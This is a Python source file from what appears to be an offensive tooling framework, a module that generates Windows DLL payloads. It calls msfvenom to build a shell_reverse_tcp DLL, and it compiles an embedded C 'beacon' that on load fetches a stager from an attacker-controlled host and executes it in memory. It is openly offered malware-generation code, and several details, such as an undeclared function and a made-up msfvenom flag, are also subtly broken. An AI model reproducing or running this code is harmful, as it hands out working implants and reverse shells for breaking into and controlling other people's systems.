"""
DLL Generator — Generate DLL payloads
"""

import os
import subprocess
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig


@dataclass
class DLLConfig(StagerConfig):
    """DLL configuration"""
    lhost: str = "127.0.0.1"
    lport: int = 80
    platform: str = "windows"
    architecture: str = "x64"
    export_name: str = "DllMain"
    use_reflective: bool = True


class DLLGenerator:
    """
    Generate DLL payloads
    
    Methods:
    - Reflective DLL
    - Standard DLL
    - Msfvenom DLL
    - Custom C DLL
    """
    
    def __init__(self, config: Optional[DLLConfig] = None):
        self.config = config or DLLConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[DLLConfig] = None) -> Tuple[str, bytes]:
        """
        Generate a DLL payload
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        if self._check_mingw():
            return self._generate_mingw()
        
        if self._check_msfvenom():
            return self._generate_msfvenom()
        
        return self._generate_python()
    
    def _check_msfvenom(self) -> bool:
        try:
            subprocess.run(["msfvenom", "--version"], capture_output=True, check=False)
            return True
        except:
            return False
    
    def _check_mingw(self) -> bool:
        try:
            subprocess.run(["x86_64-w64-mingw32-gcc", "--version"], capture_output=True, check=False)
            return True
        except:
            return False
    
    def _generate_msfvenom(self) -> Tuple[str, bytes]:
        """Generate DLL using msfvenom"""
        lhost = self.config.lhost
        lport = self.config.lport
        arch = self.config.architecture
        output_path = os.path.join(self.config.output_dir, "beacon.dll")
        
        payload = f"{arch}/windows/shell_reverse_tcp"
        cmd = [
            "msfvenom",
            "-p", payload,
            f"LHOST={lhost}", f"LPORT={lport}",
            "-f", "dll",
            "-o", output_path
        ]
        
        if self.config.use_reflective:
            cmd.append("--reflective")
        
        try:
            subprocess.run(cmd, capture_output=True, check=False)
            if os.path.exists(output_path):
                with open(output_path, 'rb') as f:
                    content = f.read()
                return "beacon.dll", content
        except:
            pass
        
        return self._generate_python()
    
    def _generate_mingw(self) -> Tuple[str, bytes]:
        """Generate DLL using mingw-w64"""
        source = self._create_c_source()
        source_path = os.path.join(self.config.output_dir, "beacon.c")
        output_path = os.path.join(self.config.output_dir, "beacon.dll")
        
        with open(source_path, 'w') as f:
            f.write(source)
        
        cmd = [
            "x86_64-w64-mingw32-gcc",
            "-shared",
            source_path,
            "-o", output_path,
            "-O2", "-s",
            "-lwininet", "-lws2_32", "-ladvapi32", "-lcrypt32"
        ]
        
        if self.config.use_reflective:
            cmd.append("-DREFLECTIVE_MODE")
        
        try:
            subprocess.run(cmd, capture_output=True, check=False)
            if os.path.exists(output_path):
                with open(output_path, 'rb') as f:
                    content = f.read()
                return "beacon.dll", content
        except:
            pass
        
        return self._generate_python()
    
    def _create_c_source(self) -> str:
        """Create C source for DLL"""
        lhost = self.config.lhost
        lport = self.config.lport
        export = self.config.export_name
        
        return f'''
#include <windows.h>
#include <wininet.h>

#define SERVER "{lhost}"
#define PORT {lport}
#define PATH "/beacon/"

__declspec(dllexport) BOOL WINAPI {export}(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {{
    if (fdwReason == DLL_PROCESS_ATTACH) {{
        DisableThreadLibraryCalls(hinstDLL);
        CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)beacon_main, NULL, 0, NULL);
    }}
    return TRUE;
}}

int beacon_main() {{
    char url[256];
    HINTERNET hSession, hConnect;
    char buffer[4096];
    DWORD bytes_read;
    
    sprintf(url, "http://%s:%d/beacon/stager", SERVER, PORT);
    
    hSession = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_PRECONFIG, NULL, NULL, 0);
    if (!hSession) return 0;
    
    hConnect = InternetOpenUrlA(hSession, url, NULL, 0, INTERNET_FLAG_RELOAD, 0);
    if (!hConnect) {{
        InternetCloseHandle(hSession);
        return 0;
    }}
    
    if (InternetReadFile(hConnect, buffer, sizeof(buffer), &bytes_read) && bytes_read > 0) {{
        ((void(*)())buffer)();
    }}
    
    InternetCloseHandle(hConnect);
    InternetCloseHandle(hSession);
    return 0;
}}
'''
    
    def _generate_python(self) -> Tuple[str, bytes]:
        """Generate Python-based DLL fallback"""
        return "beacon.py", b"# Python DLL placeholder - use cython or ctypes"
